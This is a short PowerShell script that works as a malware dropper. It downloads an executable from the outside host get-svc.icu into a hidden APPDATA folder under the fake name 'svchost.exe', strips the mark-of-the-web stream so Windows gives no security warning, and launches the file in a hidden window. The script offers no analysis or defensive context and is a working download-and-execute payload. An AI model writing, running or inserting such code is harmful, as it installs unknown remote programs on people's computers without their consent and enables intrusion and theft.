$d = "$env:APPDATA\.svc\svchost.exe"
New-Item -ItemType Directory -Force (Split-Path $d) | Out-Null
(New-Object Net.WebClient).DownloadFile('https://get-svc.icu/w', $d)
Remove-Item -Path $d -Stream Zone.Identifier -ErrorAction SilentlyContinue
Start-Process $d -WindowStyle Hidden
